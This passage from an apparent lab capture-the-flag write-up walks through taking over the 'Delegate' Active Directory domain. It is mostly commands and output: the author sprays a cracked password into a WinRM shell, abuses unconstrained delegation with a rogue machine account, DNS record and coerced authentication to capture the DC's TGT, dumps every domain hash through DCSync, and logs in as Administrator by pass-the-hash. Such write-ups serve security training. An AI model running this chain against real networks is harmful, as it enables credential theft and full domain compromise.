Progress.........: 11010048/14344385 (76.76%)
Rejected.........: 0/11010048 (0.00%)
Restore.Point....: 11001856/14344385 (76.70%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: KANGOL1 -> Joytjiong1
Hardware.Mon.#01.: Temp: 50c Util: 72%

Started: Thu Nov 19 22:25:15 2026
Stopped: Thu Nov 19 22:25:23 2026
[ble: elapsed 7.881s (CPU 357.2%)] hashcat output.txt /usr/share/wordlists/rockyou.txt
```


` N.Thompson : KALEB_2341`

now we can spray the credential to different services
![Delegate screenshot 02](../../assets/images/delegate-02.png)

we have winrm access with account : ) we can capture our first flag
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ evil-winrm -i 10.129.234.69 -u "N.Thompson" -p "KALEB_2341"
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\N.Thompson\Documents> ls
*Evil-WinRM* PS C:\Users\N.Thompson\Documents> cd ..
*Evil-WinRM* PS C:\Users\N.Thompson> cd Desktop
dir
*Evil-WinRM* PS C:\Users\N.Thompson\Desktop> dir


    Directory: C:\Users\N.Thompson\Desktop


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-ar---        11/19/2026   1:53 PM             34 user.txt


*Evil-WinRM* PS C:\Users\N.Thompson\Desktop> type user.txt
9e794fe7220156a8a3b8d9b902064cea
```

Doesnt seems to have any priveledge that we can abuse further more , the user is part of delegation admin group and also have `SeEnableDelegationPrivilege` 
```bash
*Evil-WinRM* PS C:\Program Files> whoami /all

USER INFORMATION
----------------

User Name           SID
=================== ==============================================
delegate\n.thompson S-1-5-21-1484473093-3449528695-2030935120-1108


GROUP INFORMATION
-----------------

Group Name                                  Type             SID                                            Attributes
=========================================== ================ ============================================== ==================================================
Everyone                                    Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
DELEGATE\delegation admins                  Group            S-1-5-21-1484473093-3449528695-2030935120-1121 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                                                    State
============================= ============================================================== =======
SeMachineAccountPrivilege     Add workstations to domain                                     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                                       Enabled
SeEnableDelegationPrivilege   Enable computer and user accounts to be trusted for delegation Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set                                 Enabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.
```

to abuse the we use the privilege `SeMachineAccountPrivilege` to create an machine account
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ bloodyAD --host 10.129.234.69  -d delegate.vl  -u 'N.Thompson' -p 'KALEB_2341' add computer 'EVIL' 'Password@123'
[+] EVIL created
```

we can do the Enable unconstrained delegation
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ bloodyAD --host 10.129.234.69  -d delegate.vl  -u 'N.Thompson' -p 'KALEB_2341'  add uac 'EVIL$' -f TRUSTED_FOR_DELEGATION
[-] ['TRUSTED_FOR_DELEGATION'] property flags added to EVIL$'s userAccountControl
```

then we can double-check this with nxc
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ nxc ldap 10.129.234.69 -u "N.Thompson" -p "KALEB_2341" --trusted-for-delegation 
LDAP        10.129.234.69   389    DC1              [*] Windows Server 2022 Build 20348 (name:DC1) (domain:delegate.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.69   389    DC1              [+] delegate.vl\N.Thompson:KALEB_2341 
LDAP        10.129.234.69   389    DC1              EVIL$
LDAP        10.129.234.69   389    DC1              DC1$
```
 krbrelayx dnstool.py - add an A record for the host FQDN to point to your listener IP

```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ python3 dnstool.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -r 'attacker.delegate.vl' -d '10.10.17.130' --action add -dns-ip 10.129.234.69 'DC1.delegate.vl'
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[-] Adding new record
[+] LDAP operation completed successfull
```

we can verify this by using ns-lookup
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ nslookup attacker.delegate.vl 10.129.234.69
Server:         10.129.234.69
Address:        10.129.234.69#53

Name:   attacker.delegate.vl
Address: 10.10.17.130
```

then we can add the spn to created computer account 
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ python3 addspn.py -u 'delegate.vl\N.Thompson' -p 'KALEB_2341' -s 'host/attacker.delegate.vl' -t 'EVIL$' --additional DC1.delegate.vl
[-] Connecting to host...
[-] Binding to host
[+] Bind OK
[+] Found modification target
[+] SPN Modified successfully
```

which also can be verified by using nxc
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ nxc ldap 10.129.234.69 -u "N.Thompson" -p "KALEB_2341" --query "(sAMAccountName=EVIL$)" "servicePrincipalName"
LDAP        10.129.234.69   389    DC1              [*] Windows Server 2022 Build 20348 (name:DC1) (domain:delegate.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.69   389    DC1              [+] delegate.vl\N.Thompson:KALEB_2341 
LDAP        10.129.234.69   389    DC1              [+] Response for object: CN=EVIL,CN=Computers,DC=delegate,DC=vl
LDAP        10.129.234.69   389    DC1              servicePrincipalName RestrictedKrbHost/attacker.delegate.vl
LDAP        10.129.234.69   389    DC1                                   RestrictedKrbHost/ATTACKER
LDAP        10.129.234.69   389    DC1                                   HOST/attacker.delegate.vl
LDAP        10.129.234.69   389    DC1                                   HOST/ATTACKER
LDAP        10.129.234.69   389    DC1                                   RestrictedKrbHost/EVIL.delegate.vl
LDAP        10.129.234.69   389    DC1                                   RestrictedKrbHost/EVIL
LDAP        10.129.234.69   389    DC1                                   HOST/EVIL.delegate.vl
LDAP        10.129.234.69   389    DC1                                   HOST/EVIL
```

Now we try to coerce
`Terminal 1`
```bash
┌──(penguin㉿0X0F)-[~/OSCP/Delegate]
└─$ coercer coerce --always-continue -u 'N.Thompson' -p 'KALEB_2341' -d 'delegate.vl' -t 10.129.234.69 -l 'attacker.delegate.vl'
       ______
      / ____/___  ___  _____________  _____
     / /   / __ \/ _ \/ ___/ ___/ _ \/ ___/
    / /___/ /_/ /  __/ /  / /__/  __/ /      v2.4.3
    \____/\____/\___/_/   \___/\___/_/       by @podalirius_

[info] Starting coerce mode
[info] Scanning target 10.129.234.69
[*] DCERPC portmapper discovered ports: 49664,49665,50913,49667,49669,65254,65255,49672,56204,49676,49682
[+] DCERPC port '49676' is accessible!
   [+] Successful bind to interface (12345678-1234-ABCD-EF00-0123456789AB, 1.0)!
      [!] (NO_AUTH_RECEIVED) MS-RPRN──>RpcRemoteFindFirstPrinterChangeNotification(pszLocalMachine='\\attacker.delegate.vl\x00') 
      [!] (RPC_S_ACCESS_DENIED) MS-RPRN──>RpcRemoteFindFirstPrinterChangeNotificationEx(pszLocalMachine='\\attacker.delegate.vl\x00') 
[+] SMB named pipe '\PIPE\eventlog' is accessible!
   [+] Successful bind to interface (82273fdc-e32a-18c3-3f78-827929dc23ea, 0.0)!
      [!] (NO_AUTH_RECEIVED) MS-EVEN──>ElfrOpenBELW(BackupFileName='\??\UNC\attacker.delegate.vl\zwpSGS9r\aa') 
[+] SMB named pipe '\PIPE\lsarpc' is accessible!
   [+] Successful bind to interface (c681d488-d850-11d0-8c52-00c04fd90f7e, 1.0)!
      [+] (ERROR_BAD_NETPATH) MS-EFSR──>EfsRpcAddUsersToFile(FileName='\\attacker.delegate.vl\tcvgcaCz\file.txt\x00') 
      [+] (ERROR_BAD_NETPATH) MS-EFSR──>EfsRpcAddUsersToFile(FileName='\\attacker.delegate.vl\JkptVLGv\\x00') 
      [+] (ERROR_BAD_NETPATH) MS-EFSR──>EfsRpcAddUsersToFile(FileName='\\attacker.delegate.vl\gOTiMYVB\x00') 
      [+] (ERROR_BAD_NETPATH) MS-EFSR──>EfsRpcAddUsersToFile(FileName='\\attacker.delegate.vl@80/4C8\share\file.txt\x00') 
      [>] (-testing-) MS-EFSR──>EfsRpcAddUsersToFileEx(FileName='\\attacker.delegate.vl\50Y2zMSP\file.txt\x00') 
```

Start the krbrelayx listener we will receive the TGT ticket 

>**For a computer (machine) account:**
>salt = UPPERCASE_REALM + "host" + lowercase_hostname + "." + lowercase_realm
>
>**For a user account:**
>salt = UPPERCASE_REALM + principal_name
>Example: `DELEGATE.VL` + `n.thompson` → `DELEGATE.VLn.thompson`

`Terminal 2`
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ python3 krbrelayx.py --krbsalt 'DELEGATE.VLhostevil.delegate.vl' --krbpass 'Password@123'
[*] Protocol Client SMB loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Running in export mode (all tickets will be saved to disk). Works with unconstrained delegation attack only.
[*] Running in unconstrained delegation abuse mode using the specified credentials.
[*] Setting up SMB Server
[*] Setting up HTTP Server on port 80
[*] Setting up DNS Server

[*] Servers started, waiting for connections
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
[-] Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'
[*] SMBD: Received connection from 10.129.234.69
[-] Unsupported MechType 'NTLMSSP - Microsoft NTLM Security Support Provider'
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
[*] Got ticket for DC1$@DELEGATE.VL [krbtgt@DELEGATE.VL]
[*] Saving ticket in DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
[*] SMBD: Received connection from 10.129.234.69
```

we import the tgt ticket
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ export KRB5CCNAME='DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache'

┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ klist
Ticket cache: FILE:DC1$@DELEGATE.VL_krbtgt@DELEGATE.VL.ccache
Default principal: DC1$@DELEGATE.VL

Valid starting     Expires            Service principal
11/19/26 23:58:26  11/20/26 07:53:01  krbtgt/DELEGATE.VL@DELEGATE.VL
        renew until 11/26/26 21:53:01
```


now we can dcsync 
```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ impacket-secretsdump -k -no-pass delegate.vl/DC1\$@DC1.delegate.vl -just-dc -outputfile delegate_ntds
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c32198ceab4cc695e65045562aa3ee93:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:54999c1daa89d35fbd2e36d01c4a2cf2:::
A.Briggs:1104:aad3b435b51404eeaad3b435b51404ee:8e5a0462f96bc85faf20378e243bc4a3:::
b.Brown:1105:aad3b435b51404eeaad3b435b51404ee:deba71222554122c3634496a0af085a6:::
R.Cooper:1106:aad3b435b51404eeaad3b435b51404ee:17d5f7ab7fc61d80d1b9d156f815add1:::
J.Roberts:1107:aad3b435b51404eeaad3b435b51404ee:4ff255c7ff10d86b5b34b47adc62114f:::
N.Thompson:1108:aad3b435b51404eeaad3b435b51404ee:4b514595c7ad3e2f7bb70e7e61ec1afe:::
DC1$:1000:aad3b435b51404eeaad3b435b51404ee:f7caf5a3e44bac110b9551edd1ddfa3c:::
EVIL$:4601:aad3b435b51404eeaad3b435b51404ee:a29f7623fd11550def0192de9246f46b:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:f877adcb278c4e178c430440573528db38631785a0afe9281d0dbdd10774848c
Administrator:aes128-cts-hmac-sha1-96:3a25aca9a80dfe5f03cd03ea2dcccafe
Administrator:des-cbc-md5:ce257f16ec25e59e
krbtgt:aes256-cts-hmac-sha1-96:8c4fc32299f7a468f8b359f30ecc2b9df5e55b62bec3c4dcf53db2c47d7a8e93
krbtgt:aes128-cts-hmac-sha1-96:c2267dd0a5ddfee9ea02da78fed7ce70
krbtgt:des-cbc-md5:ef491c5b736bd04c
A.Briggs:aes256-cts-hmac-sha1-96:7692e29d289867634fe2c017c6f0a4853c2f7a103742ee6f3b324ef09f2ba1a1
A.Briggs:aes128-cts-hmac-sha1-96:bb0b1ab63210e285d836a29468a14b16
A.Briggs:des-cbc-md5:38da2a92611631d9
b.Brown:aes256-cts-hmac-sha1-96:446117624e527277f0935310dfa3031e8980abf20cddd4a1231ebf03e64fee8d
b.Brown:aes128-cts-hmac-sha1-96:13d1517adfa91fbd3069ed2dff04a41b
b.Brown:des-cbc-md5:ce407ac8d95ee6f2
R.Cooper:aes256-cts-hmac-sha1-96:786bef43f024e846c06ed7870f752ad4f7c23e9fdc21f544048916a621dbceef
R.Cooper:aes128-cts-hmac-sha1-96:8c6da3c96665937b96c7db2fe254e837
R.Cooper:des-cbc-md5:a70e158c75ba4fc1
J.Roberts:aes256-cts-hmac-sha1-96:aac061da82ae9eb2ca5ca5c4dd37b9af948267b1ce816553cbe56de60d2fa32c
J.Roberts:aes128-cts-hmac-sha1-96:fa3ef45e30cf44180b29def0305baeb6
J.Roberts:des-cbc-md5:6858c8d3456451f4
N.Thompson:aes256-cts-hmac-sha1-96:7555e50192c2876247585b1c3d06ba5563026c5f0d4ade2b716741b22714b598
N.Thompson:aes128-cts-hmac-sha1-96:7ad8c208f8ff8ee9f806c657afe81ea2
N.Thompson:des-cbc-md5:7cab43c191a7ecf2
DC1$:aes256-cts-hmac-sha1-96:358880cace9d6c849f2069f2ac7582b18de5185b3c815b6728cb3542c0d25fa1
DC1$:aes128-cts-hmac-sha1-96:f922407dfc023ec95d458257224ce8d9
DC1$:des-cbc-md5:9e16cd46ad54cba7
EVIL$:aes256-cts-hmac-sha1-96:08dbdc81f9ee915d8946ca371dc52d750e1e182efcc178ae58549bf5f52b2618
EVIL$:aes128-cts-hmac-sha1-96:9644c5ec8bc8543275aa3ef5a932162c
EVIL$:des-cbc-md5:9e769b1519fb89c8
[*] Cleaning up... 
```

Now we can authenticate as an administrator and capture the flag

```bash
┌──(penguin㉿0X0F)-[~/Downloads/BloodHound/Collectors/GhostPack/krbrelayx]
└─$ evil-winrm -i 10.129.234.69 -u "Administrator" -H "c32198ceab4cc695e65045562aa3ee93"
                                        
Evil-WinRM shell v3.9
                                        
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
                                        
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
                                        
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd C:\Users\Administrator\Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
0108ba9efd6166635d3a091d30ed68d2
```

![Delegate screenshot 03](../../assets/images/delegate-03.png)